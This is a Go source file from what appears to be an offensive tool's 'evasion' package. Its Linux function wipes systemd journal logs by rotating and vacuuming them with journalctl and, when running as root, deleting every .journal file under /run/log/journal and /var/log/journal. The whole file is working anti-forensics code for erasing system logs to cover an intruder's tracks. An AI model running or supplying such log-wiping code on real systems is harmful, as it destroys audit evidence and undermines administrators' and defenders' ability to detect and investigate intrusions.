//go:build linux

package evasion

import (
	"context"
	"os"
	"os/exec"
	"strings"
)

func platformClean(ctx context.Context, o CleanOptions) ([]string, map[string]string) {
	if !o.Journal || o.Root != "" {
		return nil, nil
	}
	var actions []string
	errs := map[string]string{}
	cmds := [][]string{
		{"journalctl", "--rotate"},
		{"journalctl", "--vacuum-time=1s"},
		{"journalctl", "--vacuum-files=1"},
	}
	for _, argv := range cmds {
		if _, err := exec.LookPath(argv[0]); err != nil {
			errs["journalctl"] = err.Error()
			break
		}
		out, err := exec.CommandContext(ctx, argv[0], argv[1:]...).CombinedOutput()
		if err != nil {
			errs[strings.Join(argv, " ")] = strings.TrimSpace(string(out)) + ": " + err.Error()
			continue
		}
		actions = append(actions, strings.Join(argv, " "))
	}
	// Remove rotated/active journal files when running as root.
	if os.Geteuid() == 0 {
		for _, dir := range []string{"/run/log/journal", "/var/log/journal"} {
			entries, err := os.ReadDir(dir)
			if err != nil {
				continue
			}
			for _, e := range entries {
				p := dir + "/" + e.Name()
				if e.IsDir() {
					if sub, err := os.ReadDir(p); err == nil {
						for _, s := range sub {
							if strings.HasSuffix(s.Name(), ".journal") {
								if err := os.Remove(p + "/" + s.Name()); err == nil {
									actions = append(actions, "removed "+p+"/"+s.Name())
								}
							}
						}
					}
					continue
				}
				if strings.HasSuffix(e.Name(), ".journal") {
					if err := os.Remove(p); err == nil {
						actions = append(actions, "removed "+p)
					}
				}
			}
		}
	}
	return actions, errs
}
